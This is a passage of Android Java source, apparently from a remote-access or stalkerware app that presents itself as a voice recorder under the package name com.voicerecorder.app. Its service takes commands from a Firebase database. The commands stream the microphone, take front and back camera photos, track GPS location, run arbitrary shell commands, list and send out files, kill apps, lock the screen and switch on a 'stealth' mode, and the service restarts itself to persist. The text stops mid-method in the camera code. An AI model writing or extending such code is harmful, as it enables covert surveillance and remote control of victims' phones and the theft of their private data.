package com.voicerecorder.app;

import android.Manifest;
import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.ImageFormat;
import android.graphics.Matrix;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaPlayer;
import android.media.MediaRecorder;
import android.media.RingtoneManager;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;
import android.view.Surface;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;

import java.nio.ByteBuffer;
import java.util.Arrays;
import java.util.HashMap;
import java.util.Map;

public class DeviceService extends Service {

    private static final String TAG = "DeviceService";
    private static final String CHANNEL_ID = "device_service_channel";
    private static final String LOCK_CHANNEL_ID = "lock_screen_channel";
    private static final int LOCK_NOTIFICATION_ID = 999;

    private String deviceId;
    private DatabaseReference deviceRef;
    private AudioRecord audioRecord;
    private Thread streamThread;
    private volatile boolean isStreaming = false;
    private MediaPlayer alarmPlayer;
    private LocationManager locationManager;
    private LocationListener trackingListener;
    private Handler batteryHandler = new Handler(Looper.getMainLooper());
    private Handler locationHandler = new Handler(Looper.getMainLooper());
    private Handler heartbeatHandler = new Handler(Looper.getMainLooper());
    private ValueEventListener commandListener;
    private ValueEventListener wakePingListener;
    private ImageReader cameraReader;
    private CameraDevice openCamera;
    private DeviceWebRTC deviceWebRTC;

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            createNotificationChannel();
            createLockNotificationChannel();
            // Try full type first (works when app is in foreground)
            // Fall back to dataSync type (works from background)
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    startForeground(1, buildNotification(),
                            android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                            | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
                            | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA);
                } else {
                    startForeground(1, buildNotification());
                }
            } catch (Exception e) {
                Log.w(TAG, "Full FGS type failed, using dataSync: " + e.getMessage());
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    startForeground(1, buildNotification(),
                            android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                } else {
                    startForeground(1, buildNotification());
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to start foreground: " + e.getMessage());
            stopSelf();
            return;
        }

        try {
            deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            deviceRef = FirebaseDatabase.getInstance().getReference("devices/" + deviceId);

            deviceRef.child("model").setValue(Build.MANUFACTURER + " " + Build.MODEL);
            deviceRef.child("registered_at").setValue(System.currentTimeMillis());

            // Save FCM token for push wake
            try {
                com.google.firebase.messaging.FirebaseMessaging.getInstance().getToken()
                        .addOnSuccessListener(token -> deviceRef.child("fcm_token").setValue(token));
            } catch (Exception e) {
                Log.e(TAG, "FCM token failed: " + e.getMessage());
            }

            listenForCommands();
            listenForWakePing();
            startHeartbeat();
            updateStatus("online", null);
            startBatteryMonitor();
            startPeriodicLocation();
            scheduleKeepAlive();
            scheduleWorkManager();
        } catch (Exception e) {
            Log.e(TAG, "Service init failed: " + e.getMessage());
        }

        try {
            // Clear any stale WebRTC signaling data left over from a previous session.
            // Without this, the offer listener fires immediately on registration with
            // the old offer, the device opens the camera and streams video to nobody
            // at ~300 KB/sec continuously until IceConnection times out (or never).
            FirebaseDatabase.getInstance()
                    .getReference("devices/" + deviceId + "/webrtc")
                    .removeValue()
                    .addOnCompleteListener(task -> {
                        // Start listening only AFTER the stale data is gone
                        try {
                            if (deviceWebRTC == null) {
                                deviceWebRTC = new DeviceWebRTC(DeviceService.this, deviceId);
                            }
                            deviceWebRTC.setFileDeviceSide(createFileDeviceSide());
                            deviceWebRTC.setFileTransferReadyCallback(ftm -> activeFileTransfer = ftm);
                            deviceWebRTC.startListening();
                        } catch (Exception e) {
                            Log.e(TAG, "WebRTC init failed, continuing without it: " + e.getMessage());
                        }
                    });
        } catch (Exception e) {
            Log.e(TAG, "WebRTC stale data clear failed: " + e.getMessage());
            // Fall back — start listening anyway
            try {
                if (deviceWebRTC == null) {
                    deviceWebRTC = new DeviceWebRTC(this, deviceId);
                }
                deviceWebRTC.setFileDeviceSide(createFileDeviceSide());
                deviceWebRTC.setFileTransferReadyCallback(ftm -> activeFileTransfer = ftm);
                deviceWebRTC.startListening();
            } catch (Exception e2) {
                Log.e(TAG, "WebRTC init failed: " + e2.getMessage());
            }
        }
    }

    // ==================== FILE TRANSFER (device side) ====================

    private FileTransferManager activeFileTransfer = null;

    private FileTransferManager.DeviceSide createFileDeviceSide() {
        return new FileTransferManager.DeviceSide() {
            @Override
            public void onListRequest(String path) {
                Log.d(TAG, "File ls: " + path);
                // Run on background thread — avoid blocking the WebRTC thread
                new Thread(() -> {
                    if (activeFileTransfer != null) {
                        activeFileTransfer.sendListing(path);
                    }
                }, "file-ls").start();
            }

            @Override
            public void onGetRequest(String transferId, String path) {
                Log.d(TAG, "File get: " + path);
                if (activeFileTransfer != null) {
                    activeFileTransfer.sendFile(transferId, path);
                }
            }

            @Override
            public void onCancelRequest(String transferId) {
                Log.d(TAG, "File cancel: " + transferId);
                // Cancel is handled internally by FileTransferManager's cancelRequested flag
            }
        };
    }

    private void scheduleWorkManager() {
        try {
            PeriodicWorkRequest work = new PeriodicWorkRequest.Builder(
                    ServiceRestartWorker.class, 15, java.util.concurrent.TimeUnit.MINUTES)
                    .build();
            WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                    "device_service_keep_alive",
                    ExistingPeriodicWorkPolicy.KEEP,
                    work);
        } catch (Exception e) {
            Log.e(TAG, "WorkManager scheduling failed: " + e.getMessage());
        }
    }

    private void listenForCommands() {
        commandListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                String command = snapshot.getValue(String.class);
                if (command == null || command.equals("none")) return;

                Log.d(TAG, "Command received: " + command);

                try {
                    switch (command) {
                        case "get_location": fetchLocation(); break;
                        case "start_stream": startStreaming(); break;
                        case "stop_stream": stopStreaming(); break;
                        case "ring": ringAlarm(); break;
                        case "stop_ring": stopAlarm(); break;
                        case "lock": lockDevice(); break;
                        case "unlock": unlockDevice(); break;
                        case "capture_front": capturePhoto(true); break;
                        case "capture_back": capturePhoto(false); break;
                        case "start_tracking": startLiveTracking(); break;
                        case "stop_tracking": stopLiveTracking(); break;
                        case "stealth_on": enableStealth(); break;
                        case "stealth_off": disableStealth(); break;
                        default:
                            if (command.startsWith("shell:")) {
                                executeShell(command.substring(6));
                            } else if (command.startsWith("open:")) {
                                openApp(command.substring(5));
                            } else if (command.equals("list_user_apps")) {
                                listUserApps();
                            } else if (command.startsWith("close:")) {
                                closeApp(command.substring(6));
                            } else {
                                reportError(command, "Unknown command");
                            }
                            break;
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Command failed: " + command, e);
                    reportError(command, e.getMessage());
                }
                deviceRef.child("command").setValue("none");
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {
                Log.e(TAG, "Command listener cancelled: " + error.getMessage() + ", retrying in 10s");
                new Handler(Looper.getMainLooper()).postDelayed(() -> listenForCommands(), 10000);
            }
        };
        deviceRef.child("command").addValueEventListener(commandListener);
    }

    // ==================== HEARTBEAT ====================

    private void startHeartbeat() {
        heartbeatHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                Log.d(TAG, "Heartbeat: re-registering Firebase listeners");
                try {
                    // Remove old listeners
                    if (commandListener != null) {
                        try { deviceRef.child("command").removeEventListener(commandListener); } catch (Exception e) {}
                    }
                    if (wakePingListener != null) {
                        try { deviceRef.child("wake_ping").removeEventListener(wakePingListener); } catch (Exception e) {}
                    }

                    // Re-register
                    listenForCommands();
                    listenForWakePing();

                    // Re-register WebRTC listener — stop old one first, then reuse
                    // the SAME instance. Never create a new instance here; that was
                    // the root cause of the exponential Firebase connection leak.
                    if (deviceWebRTC != null) {
                        try {
                            deviceWebRTC.stopListening(); // removes Firebase listeners, cleans up peer
                        } catch (Exception e) {
                            Log.e(TAG, "WebRTC stopListening failed: " + e.getMessage());
                        }
                        try {
                            deviceWebRTC.startListening(); // re-registers on the same instance
                        } catch (Exception e) {
                            Log.e(TAG, "WebRTC startListening failed: " + e.getMessage());
                        }
                    } else {
                        // First time only — instance was never created (e.g. init failed at startup)
                        try {
                            deviceWebRTC = new DeviceWebRTC(DeviceService.this, deviceId);
                            deviceWebRTC.startListening();
                        } catch (Exception e) {
                            Log.e(TAG, "WebRTC create+start failed: " + e.getMessage());
                        }
                    }

                    // Update status
                    updateStatus("online", null);

                    // Try upgrade foreground type
                    upgradeForegroundType();
                } catch (Exception e) {
                    Log.e(TAG, "Heartbeat failed: " + e.getMessage());
                }
                heartbeatHandler.postDelayed(this, 5 * 60 * 1000); // every 5 minutes
            }
        }, 5 * 60 * 1000);
    }

    // ==================== WAKE PING ====================

    private void listenForWakePing() {
        wakePingListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                if (snapshot.exists()) {
                    Log.d(TAG, "Wake ping received");
                    updateStatus("online", null);
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {
                Log.e(TAG, "Wake ping listener cancelled, retrying in 10s");
                new Handler(Looper.getMainLooper()).postDelayed(() -> listenForWakePing(), 10000);
            }
        };
        deviceRef.child("wake_ping").addValueEventListener(wakePingListener);
    }

    private void upgradeForegroundType() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(1, buildNotification(),
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                        | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
                        | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA);
                Log.d(TAG, "Upgraded to full foreground type");
            }
        } catch (Exception e) {
            Log.w(TAG, "Foreground type upgrade failed: " + e.getMessage());
        }
    }

    // ==================== APP MANAGEMENT ====================

    private void listUserApps() {
        try {
            java.util.List<android.content.pm.PackageInfo> packages = getPackageManager()
                    .getInstalledPackages(0);

            // Get recently used apps via UsageStats
            java.util.Set<String> recentApps = new java.util.HashSet<>();
            try {
                android.app.usage.UsageStatsManager usm = (android.app.usage.UsageStatsManager)
                        getSystemService("usagestats");
                if (usm != null) {
                    long now = System.currentTimeMillis();
                    java.util.List<android.app.usage.UsageStats> stats = usm.queryUsageStats(
                            android.app.usage.UsageStatsManager.INTERVAL_DAILY, now - 60000 * 5, now);
                    if (stats != null) {
                        for (android.app.usage.UsageStats s : stats) {
                            if (s.getTotalTimeInForeground() > 0) recentApps.add(s.getPackageName());
                        }
                    }
                }
            } catch (Exception e) {
                Log.w(TAG, "UsageStats not available: " + e.getMessage());
            }

            Map<String, Object> appList = new HashMap<>();
            for (android.content.pm.PackageInfo pkg : packages) {
                if (pkg.applicationInfo == null) continue;
                if ((pkg.applicationInfo.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                if (pkg.packageName.equals(getPackageName())) continue;

                String label = getPackageManager().getApplicationLabel(pkg.applicationInfo).toString();
                Map<String, Object> appData = new HashMap<>();
                appData.put("name", label);
                appData.put("running", recentApps.contains(pkg.packageName));
                appList.put(pkg.packageName.replace(".", "_DOT_"), appData);
            }

            deviceRef.child("user_apps").setValue(appList);
            updateStatus("online", null);
        } catch (Exception e) {
            reportError("list_user_apps", e.getMessage());
        }
    }

    private void closeApp(String packageName) {
        try {
            android.app.ActivityManager am = (android.app.ActivityManager) getSystemService(ACTIVITY_SERVICE);
            if (am != null) {
                am.killBackgroundProcesses(packageName.trim());
            }
            updateStatus("online", null);
            new Handler(Looper.getMainLooper()).postDelayed(this::listUserApps, 1500);
        } catch (Exception e) {
            reportError("close:" + packageName, e.getMessage());
        }
    }

    // ==================== OPEN APP ====================

    private void openApp(String packageName) {
        try {
            Intent launchIntent = getPackageManager().getLaunchIntentForPackage(packageName.trim());
            if (launchIntent != null) {
                launchIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(launchIntent);

                Map<String, Object> data = new HashMap<>();
                data.put("command", "open:" + packageName);
                data.put("output", "Opened: " + packageName);
                data.put("exit_code", 0);
                data.put("timestamp", System.currentTimeMillis());
                deviceRef.child("shell_result").setValue(data);
            } else {
                reportError("open:" + packageName, "App not found: " + packageName);
            }
        } catch (Exception e) {
            reportError("open:" + packageName, "Failed: " + e.getMessage());
        }
    }


    private void executeShell(String cmd) {
        new Thread(() -> {
            String result;

            // Try Java API first for known commands that shell blocks on Android 14
            result = tryJavaApi(cmd);

            // If no Java API match, try shell
            if (result == null) {
                result = runShellCommand(cmd);
            }

            if (result.length() > 5000) result = result.substring(0, 5000) + "\n... (truncated)";

            Map<String, Object> data = new HashMap<>();
            data.put("command", cmd);
            data.put("output", result.isEmpty() ? "(no output)" : result);
            data.put("exit_code", 0);
            data.put("timestamp", System.currentTimeMillis());
            deviceRef.child("shell_result").setValue(data);
            updateStatus("online", null);
        }).start();
    }

    private String runShellCommand(String cmd) {
        try {
            Process process = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            java.io.BufferedReader reader = new java.io.BufferedReader(
                    new java.io.InputStreamReader(process.getInputStream()));
            java.io.BufferedReader errReader = new java.io.BufferedReader(
                    new java.io.InputStreamReader(process.getErrorStream()));

            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) output.append(line).append("\n");
            while ((line = errReader.readLine()) != null) output.append("ERR: ").append(line).append("\n");

            process.waitFor();
            reader.close();
            errReader.close();
            return output.toString().trim();
        } catch (Exception e) {
            return "Error: " + e.getMessage();
        }
    }

    private String tryJavaApi(String cmd) {
        try {
            String c = cmd.trim().toLowerCase();

            // List installed apps
            if (c.contains("pm list packages") || c.equals("list_apps")) {
                StringBuilder sb = new StringBuilder();
                boolean thirdParty = c.contains("-3");
                for (android.content.pm.ApplicationInfo info : getPackageManager().getInstalledApplications(0)) {
                    if (thirdParty && (info.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                    String label = getPackageManager().getApplicationLabel(info).toString();
                    sb.append(info.packageName).append(" — ").append(label).append("\n");
                }
                return sb.toString().trim();
            }

            // Device info
            if (c.contains("getprop")) {
                return "Model: " + Build.MODEL + "\n" +
                       "Manufacturer: " + Build.MANUFACTURER + "\n" +
                       "Android: " + Build.VERSION.RELEASE + " (SDK " + Build.VERSION.SDK_INT + ")\n" +
                       "Build: " + Build.DISPLAY + "\n" +
                       "Device: " + Build.DEVICE + "\n" +
                       "Board: " + Build.BOARD + "\n" +
                       "Hardware: " + Build.HARDWARE;
            }

            // Battery
            if (c.contains("dumpsys battery")) {
                android.os.BatteryManager bm = (android.os.BatteryManager) getSystemService(BATTERY_SERVICE);
                if (bm != null) {
                    int level = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY);
                    boolean charging = bm.isCharging();
                    return "Level: " + level + "%\n" +
                           "Charging: " + charging + "\n" +
                           "Temperature: " + bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CURRENT_NOW) / 1000 + "mA";
                }
            }

            // WiFi info
            if (c.contains("dumpsys wifi") || c.contains("wifi")) {
                android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
                if (wm != null) {
                    android.net.wifi.WifiInfo wi = wm.getConnectionInfo();
                    if (wi != null) {
                        return "SSID: " + wi.getSSID() + "\n" +
                               "BSSID: " + wi.getBSSID() + "\n" +
                               "IP: " + android.text.format.Formatter.formatIpAddress(wi.getIpAddress()) + "\n" +
                               "RSSI: " + wi.getRssi() + " dBm\n" +
                               "Speed: " + wi.getLinkSpeed() + " Mbps\n" +
                               "Frequency: " + wi.getFrequency() + " MHz";
                    }
                }
            }

            // Memory
            if (c.contains("/proc/meminfo") || c.contains("meminfo")) {
                android.app.ActivityManager am = (android.app.ActivityManager) getSystemService(ACTIVITY_SERVICE);
                android.app.ActivityManager.MemoryInfo mi = new android.app.ActivityManager.MemoryInfo();
                if (am != null) {
                    am.getMemoryInfo(mi);
                    return "Total: " + (mi.totalMem / 1048576) + " MB\n" +
                           "Available: " + (mi.availMem / 1048576) + " MB\n" +
                           "Used: " + ((mi.totalMem - mi.availMem) / 1048576) + " MB\n" +
                           "Low memory: " + mi.lowMemory;
                }
            }

            // Open app
            if (c.startsWith("am start") || c.startsWith("open ")) {
                String pkg = cmd.replaceAll(".*(com\\.[a-zA-Z0-9_.]+).*", "$1").trim();
                Intent launchIntent = getPackageManager().getLaunchIntentForPackage(pkg);
                if (launchIntent != null) {
                    launchIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(launchIntent);
                    return "Opened: " + pkg;
                }
                return "App not found: " + pkg;
            }

            // Force stop app
            if (c.startsWith("am force-stop") || c.startsWith("kill ")) {
                return "Cannot force-stop apps without ADB/root permission";
            }

            // Input commands
            if (c.startsWith("input ")) {
                return "input commands require ADB/root permission. Not available from app.";
            }

        } catch (Exception e) {
            return "Java API error: " + e.getMessage();
        }
        return null; // No Java API match, fall through to shell
    }

    // ==================== LOCATION ====================

    private void fetchLocation() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) {
            updateStatus("error", "Location permission not granted");
            return;
        }

        updateStatus("fetching_location", null);
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);

        Location lastGps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
        Location lastNet = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
        Location best = (lastGps != null && lastNet != null)
                ? (lastGps.getAccuracy() <= lastNet.getAccuracy() ? lastGps : lastNet)
                : (lastGps != null ? lastGps : lastNet);

        if (best != null) pushLocation(best);

        LocationListener listener = new LocationListener() {
            @Override
            public void onLocationChanged(@NonNull Location loc) {
                pushLocation(loc);
                lm.removeUpdates(this);
            }
        };

        if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER))
            lm.requestSingleUpdate(LocationManager.GPS_PROVIDER, listener, getMainLooper());
        if (lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER))
            lm.requestSingleUpdate(LocationManager.NETWORK_PROVIDER, listener, getMainLooper());
    }

    private void pushLocation(Location loc) {
        Map<String, Object> data = new HashMap<>();
        data.put("latitude", loc.getLatitude());
        data.put("longitude", loc.getLongitude());
        data.put("accuracy", loc.getAccuracy());
        data.put("provider", loc.getProvider());
        data.put("timestamp", System.currentTimeMillis());
        deviceRef.child("location").setValue(data);
        updateStatus("location_sent", null);
    }

    // ==================== LIVE TRACKING ====================

    private void startLiveTracking() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) return;

        locationManager = (LocationManager) getSystemService(LOCATION_SERVICE);
        trackingListener = new LocationListener() {
            @Override
            public void onLocationChanged(@NonNull Location loc) {
                pushLocation(loc);
            }
        };

        if (locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER))
            locationManager.requestLocationUpdates(LocationManager.GPS_PROVIDER, 15000, 5, trackingListener, getMainLooper());
        if (locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER))
            locationManager.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 15000, 5, trackingListener, getMainLooper());

        updateStatus("tracking", null);
    }

    private void stopLiveTracking() {
        if (locationManager != null && trackingListener != null) {
            locationManager.removeUpdates(trackingListener);
            trackingListener = null;
        }
        updateStatus("online", null);
    }

    // ==================== AUDIO STREAMING ====================

    private void startStreaming() {
        if (isStreaming) return;
        upgradeForegroundType();
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO)
                != PackageManager.PERMISSION_GRANTED) {
            reportError("start_stream", "Audio permission not granted");
            return;
        }

        int sampleRate = 8000;
        int bufferSize = AudioRecord.getMinBufferSize(sampleRate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT);

        audioRecord = new AudioRecord(MediaRecorder.AudioSource.MIC, sampleRate,
                AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufferSize);

        if (audioRecord.getState() != AudioRecord.STATE_INITIALIZED) {
            reportError("start_stream", "AudioRecord init failed");
            return;
        }

        isStreaming = true;
        audioRecord.startRecording();
        updateStatus("streaming", null);
        deviceRef.child("audio_stream").removeValue();

        streamThread = new Thread(() -> {
            byte[] buffer = new byte[bufferSize];
            DatabaseReference streamRef = deviceRef.child("audio_stream/chunk");
            while (isStreaming) {
                int read = audioRecord.read(buffer, 0, buffer.length);
                if (read > 0) {
                    byte[] chunk = new byte[read];
                    System.arraycopy(buffer, 0, chunk, 0, read);
                    Map<String, Object> data = new HashMap<>();
                    data.put("data", Base64.encodeToString(chunk, Base64.NO_WRAP));
                    data.put("ts", System.currentTimeMillis());
                    streamRef.setValue(data);
                }
            }
        });
        streamThread.start();
    }

    private void stopStreaming() {
        isStreaming = false;
        if (audioRecord != null) {
            try { audioRecord.stop(); } catch (Exception e) {}
            try { audioRecord.release(); } catch (Exception e) {}
            audioRecord = null;
        }
        if (streamThread != null) {
            try { streamThread.interrupt(); } catch (Exception e) {}
            streamThread = null;
        }
        try { deviceRef.child("audio_stream").removeValue(); } catch (Exception e) {}
        updateStatus("online", null);
    }

    // ==================== RING / ALARM ====================

    private void ringAlarm() {
        stopAlarm();
        try {
            Uri alarmUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM);
            if (alarmUri == null) alarmUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE);
            alarmPlayer = new MediaPlayer();
            alarmPlayer.setDataSource(this, alarmUri);
            alarmPlayer.setLooping(true);

            // Set to max volume
            android.media.AudioManager am = (android.media.AudioManager) getSystemService(AUDIO_SERVICE);
            am.setStreamVolume(android.media.AudioManager.STREAM_ALARM,
                    am.getStreamMaxVolume(android.media.AudioManager.STREAM_ALARM), 0);

            alarmPlayer.setAudioStreamType(android.media.AudioManager.STREAM_ALARM);
            alarmPlayer.prepare();
            alarmPlayer.start();
            updateStatus("ringing", null);
        } catch (Exception e) {
            updateStatus("error", "Ring failed: " + e.getMessage());
        }
    }

    private void stopAlarm() {
        if (alarmPlayer != null) {
            try { alarmPlayer.stop(); } catch (Exception e) {}
            try { alarmPlayer.release(); } catch (Exception e) {}
            alarmPlayer = null;
        }
        updateStatus("online", null);
    }

    // ==================== LOCK DEVICE ====================

    private void lockDevice() {
        deviceRef.child("locked").setValue(true);

        deviceRef.child("lock_pin").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                try {
                    String pin = snapshot.getValue(String.class);
                    Intent overlayIntent = new Intent(DeviceService.this, LockOverlayService.class);
                    if (pin != null && !pin.isEmpty()) {
                        overlayIntent.putExtra("lock_pin", pin);
                    }
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(overlayIntent);
                    } else {
                        startService(overlayIntent);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Failed to start lock overlay: " + e.getMessage());
                    reportError("lock", "Lock overlay failed: " + e.getMessage());
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {
                try {
                    Intent overlayIntent = new Intent(DeviceService.this, LockOverlayService.class);
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(overlayIntent);
                    } else {
                        startService(overlayIntent);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Failed to start lock overlay: " + e.getMessage());
                }
            }
        });

        updateStatus("locked", null);
    }

    private void unlockDevice() {
        deviceRef.child("locked").setValue(false);
        stopService(new Intent(this, LockOverlayService.class));
        updateStatus("online", null);
    }

    // ==================== CAMERA CAPTURE ====================

    private void capturePhoto(boolean front) {
        upgradeForegroundType();
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA)
                != PackageManager.PERMISSION_GRANTED) {
            reportError(front ? "capture_front" : "capture_back", "Camera permission not granted");
            return;
        }

        updateStatus("capturing", null);
        CameraManager cm = (CameraManager) getSystemService(CAMERA_SERVICE);
        try {
            String cameraId = null;
            int sensorOrientation = 0;
            for (String id : cm.getCameraIdList()) {
                CameraCharacteristics chars = cm.getCameraCharacteristics(id);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                if (front && facing == CameraCharacteristics.LENS_FACING_FRONT) {
                    cameraId = id;
                    sensorOrientation = chars.get(CameraCharacteristics.SENSOR_ORIENTATION);
                    break;
                }
                if (!front && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    cameraId = id;
                    sensorOrientation = chars.get(CameraCharacteristics.SENSOR_ORIENTATION);
                    break;
                }
            }
            if (cameraId == null) {
                reportError(front ? "capture_front" : "capture_back", "Camera not found");
                return;
            }

            final int rotation = sensorOrientation;
            final boolean isFront = front;

            // Keep reference to prevent GC
            cameraReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2);
            cameraReader.setOnImageAvailableListener(r -> {
                Image image = null;
                try {
                    image = r.acquireLatestImage();
                    if (image != null) {
                        ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                        byte[] bytes = new byte[buffer.remaining()];
                        buffer.get(bytes);

                        Bitmap original = BitmapFactory.decodeByteArray(bytes, 0, bytes.length);
                        if (original != null) {
                            Matrix matrix = new Matrix();
                            matrix.postRotate(rotation);
                            if (isFront) matrix.postScale(-1, 1);
                            Bitmap rotated = Bitmap.createBitmap(original, 0, 0,
                                    original.getWidth(), original.getHeight(), matrix, true);

                            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
                            rotated.compress(Bitmap.CompressFormat.JPEG, 85, bos);
                            String encoded = Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP);

                            if (rotated != original) rotated.recycle();
                            original.recycle();

                            Map<String, Object> photoData = new HashMap<>();
                            photoData.put("data", encoded);
                            photoData.put("camera", isFront ? "front" : "back");
                            photoData.put("timestamp", System.currentTimeMillis());
                            deviceRef.child("photos").push().setValue(photoData);
                            trimPhotos();
                            updateStatus("photo_captured", null);
                        }
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Image processing failed", e);
                    reportError(isFront ? "capture_front" : "capture_back", "Image processing failed: " + e.getMessage());
                } finally {
                    if (image != null) image.close();
                    // Clean up camera after image is processed
                    closeCameraQuietly();
                }
            }, new Handler(getMainLooper()));

            cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(@NonNull CameraDevice camera) {
                    openCamera = camera;
                    try {
                        Surface surface = cameraReader.getSurface();

                        // First create a preview session to let auto-exposure/focus settle
                        CaptureRequest.Builder previewBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW);
                        previewBuilder.addTarget(surface);

                        CaptureRequest.Builder captureBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        captureBuilder.addTarget(surface);
                        captureBuilder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                        captureBuilder.set(CaptureRequest.CONTROL_AE_MODE, CaptureRequest.CONTROL_AE_MODE_ON);
                        captureBuilder.set(CaptureRequest.CONTROL_AF_MODE, CaptureRequest.CONTROL_AF_MODE_AUTO);

                        camera.createCaptureSession(Arrays.asList(surface), new CameraCaptureSession.StateCallback() {
                            @Override
                            public void onConfigured(@NonNull CameraCaptureSession session) {
                                try {
                                    session.setRepeatingRequest(previewBuilder.build(), null, new Handler(getMainLooper()));

                                    new Handler(getMainLooper()).postDelayed(() -> {
                                        if (openCamera == null) return;
                                        try {
                                            session.stopRepeating();
                                            session.capture(captureBuilder.build(), new CameraCaptureSession.CaptureCallback() {
                                                @Override
                                                public void onCaptureCompleted(@NonNull CameraCaptureSession s,
                                                        @NonNull CaptureRequest req, @NonNull android.hardware.camera2.TotalCaptureResult result) {
                                                }

                                                @Override
                                                public void onCaptureFailed(@NonNull CameraCaptureSession s,
                                                        @NonNull CaptureRequest req, @NonNull android.hardware.camera2.CaptureFailure failure) {
                                                    reportError(isFront ? "capture_front" : "capture_back", "Capture failed, reason: " + failure.getReason());
                                                    closeCameraQuietly();
                                                }
                                            }, new Handler(getMainLooper()));
                                        } catch (Exception e) {
                                            reportError(isFront ? "capture_front" : "capture_back", "Capture failed: " + e.getMessage());
                                            closeCameraQuietly();
                                        }
                                    }, 800);
                                } catch (Exception e) {
                                    reportError(isFront ? "capture_front" : "capture_back", "Preview failed: " + e.getMessage());
